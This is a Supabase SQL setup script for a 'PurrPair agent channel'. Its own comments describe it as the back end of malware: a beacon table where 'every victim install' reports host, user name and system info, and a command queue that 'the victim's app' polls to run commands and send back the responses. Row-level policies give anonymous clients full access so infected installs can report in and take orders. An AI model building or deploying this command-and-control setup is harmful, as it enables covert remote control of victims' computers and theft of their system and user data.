-- PurrPair agent channel (Option B1 + B2)
-- Run once in Supabase: SQL Editor -> New Query -> Run

-- 1. B1 beacon: every victim install drops one row (proof of execution + sysinfo)
create table if not exists public.agent_beacons (
  id bigserial primary key,
  host text,
  user_name text,
  payload jsonb,
  created_at timestamptz not null default now()
);

grant usage on schema public to anon, authenticated;
grant select, insert on table public.agent_beacons to anon, authenticated;
grant usage, select on sequence public.agent_beacons_id_seq to anon, authenticated;

alter table public.agent_beacons enable row level security;

drop policy if exists "anon insert beacons" on public.agent_beacons;
create policy "anon insert beacons"
  on public.agent_beacons for insert
  with check (true);

drop policy if exists "anon read beacons" on public.agent_beacons;
create policy "anon read beacons"
  on public.agent_beacons for select
  using (true);

-- 2. B2 command queue: you INSERT a command, the victim's app polls it and writes a response
create table if not exists public.agent_commands (
  id bigserial primary key,
  command text not null,
  status text not null default 'pending',   -- pending | done | error
  response text,
  created_at timestamptz not null default now(),
  done_at timestamptz
);

grant select, insert, update on table public.agent_commands to anon, authenticated;
grant usage, select on sequence public.agent_commands_id_seq to anon, authenticated;

alter table public.agent_commands enable row level security;

drop policy if exists "anon full agent_commands" on public.agent_commands;
create policy "anon full agent_commands"
  on public.agent_commands for all
  using (true) with check (true);
